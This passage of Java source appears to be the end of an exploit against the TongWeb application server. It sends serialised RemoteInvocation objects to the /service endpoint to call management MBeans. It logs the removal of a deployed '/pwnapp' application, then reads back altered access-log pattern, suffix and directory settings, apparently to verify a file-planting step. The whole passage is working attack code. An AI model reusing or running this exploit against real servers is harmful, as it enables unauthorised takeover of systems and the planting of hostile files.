        System.out.println("[5/5] invoke Deployer.unmanageApp(/pwnapp) : HTTP " + httpResponse.getStatusCode());

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"pattern"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] AccessLog.pattern = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(accessLogMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"suffix"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] AccessLog.suffix = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogEnabled"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[server].accesslogEnabled = " + readValue(httpResponse));

        innner = new com.tongweb.common.remotecall.RemoteInvocation();
        innner.setTargetBean(virtualHostMBean);
        innner.setMethodType(MethodType.getAttribute);
        innner.setArguments(new Object[]{"accesslogDir"});
        args = new Object[]{innner};
        remoteInvocation = new RemoteInvocation(method, paramTypes, args);
        baos = new ByteArrayOutputStream();
        oos = new ObjectOutputStream(baos);
        oos.writeObject(remoteInvocation);
        httpResponse = HttpTools.postResponse(service, baos.toByteArray());
        System.out.println("[verify] VirtualHost[server].accesslogDir = " + readValue(httpResponse));
    }

    /** 反序列化 /service 响应里的两层 RemoteInvocationResult，取出内层 value；失败时返回异常文本。 */
    private static String readValue(HttpResponse httpResponse) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(httpResponse.getBody()));
        org.springframework.remoting.support.RemoteInvocationResult wire = (org.springframework.remoting.support.RemoteInvocationResult) ois.readObject();
        if (wire.getException() != null) {
            return "<WIRE-EXCEPTION> " + wire.getException();
        }
        Object inner = wire.getValue();
        if (inner instanceof com.tongweb.common.remotecall.RemoteInvocationResult) {
            com.tongweb.common.remotecall.RemoteInvocationResult result = (com.tongweb.common.remotecall.RemoteInvocationResult) inner;
            if (result.hasException()) {
                return "<EXCEPTION> " + result.getException();
            }
            return String.valueOf(result.getValue());
        }
        return String.valueOf(inner);
    }

}
